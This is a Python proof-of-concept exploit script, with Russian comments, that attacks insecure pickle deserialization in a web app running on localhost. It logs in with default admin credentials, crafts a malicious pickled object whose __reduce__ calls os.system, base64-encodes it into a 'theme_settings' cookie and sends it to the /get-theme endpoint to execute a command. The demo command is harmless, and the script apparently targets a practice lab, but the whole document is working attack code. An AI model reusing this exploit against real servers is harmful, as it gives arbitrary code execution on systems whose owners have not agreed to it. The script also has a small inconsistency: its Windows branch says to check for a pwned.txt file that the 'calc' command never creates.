import pickle
import base64
import os
import requests

TARGET = "http://localhost:5000"
LOGIN = "admin"
PASSWORD = "admin123"

session = requests.Session()

# Логинимся
session.post(f"{TARGET}/login", data={"login": LOGIN, "password": PASSWORD})

# ВНИМАНИЕ: команда зависит от ОС!
# Для Windows:
COMMAND = "calc"
# Для Linux:
# COMMAND = "touch /tmp/pwned.txt"

class Exploit:
    def __reduce__(self):
        return (os.system, (COMMAND,))

malicious_pickle = pickle.dumps(Exploit())
malicious_cookie = base64.b64encode(malicious_pickle).decode()

# Сначала создадим папку C:\temp на Windows (если нет)
if os.name == 'nt':
    os.makedirs("C:\\temp", exist_ok=True)

session.cookies.set("theme_settings", malicious_cookie)
resp = session.get(f"{TARGET}/get-theme")

print(f"Статус: {resp.status_code}")
print(f"Ответ сервера: {resp.text[:200]}")
print(f"\nПроверь файл:")
if os.name == 'nt':
    print("  C:\\temp\\pwned.txt")
else:
    print("  /tmp/pwned.txt")